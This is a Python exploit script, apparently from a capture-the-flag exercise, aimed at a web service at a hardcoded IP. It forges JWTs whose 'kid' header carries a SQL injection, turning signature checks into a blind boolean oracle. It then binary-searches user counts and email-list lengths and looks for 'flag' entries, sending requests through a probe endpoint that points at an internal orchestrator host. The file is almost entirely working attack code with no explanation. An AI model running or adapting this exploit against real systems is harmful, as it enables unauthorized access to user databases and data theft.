import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=4, sl=0.15):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=20) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.6)
        except Exception: time.sleep(0.6)
    raise RuntimeError("oracle failed")
def intval(expr,lo=0,hi=2000):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
print("total users:", intval("SELECT count(*) FROM users",0,5000), flush=True)
for q,label in [
 ("SELECT count(*) FROM users WHERE role<>'viewer'","non-viewer"),
 ("SELECT count(*) FROM users WHERE email LIKE '%@continuum%'","@continuum"),
 ("SELECT count(*) FROM users WHERE email LIKE '%@continuum.local%'","@continuum.local"),
 ("SELECT count(*) FROM users WHERE email LIKE '%@continuum.test%'","@continuum.test"),
 ("SELECT count(*) FROM users WHERE email LIKE '%@example.test%'","@example.test"),
 ("SELECT count(*) FROM users WHERE email LIKE '%@example.com%'","@example.com"),
 ("SELECT count(*) FROM users WHERE email LIKE 'room%'","room prefix"),
 ("SELECT count(*) FROM users WHERE email LIKE '%room%'","room any"),
 ("SELECT count(*) FROM users WHERE email LIKE '%flag%'","flag any"),
 ("SELECT length(group_concat(email,'|')) FROM users WHERE email LIKE '%@continuum%'","@continuum concat len"),
 ("SELECT length(group_concat(email,'|')) FROM users WHERE email LIKE '%room%'","room concat len"),
]:
    try:
        if 'length(' in q: print(label, intval(q,0,2000), flush=True)
        else: print(label, oracle(f"({q})>0"), flush=True)
    except Exception as e: print("err",label,e,flush=True)
print("DONE")
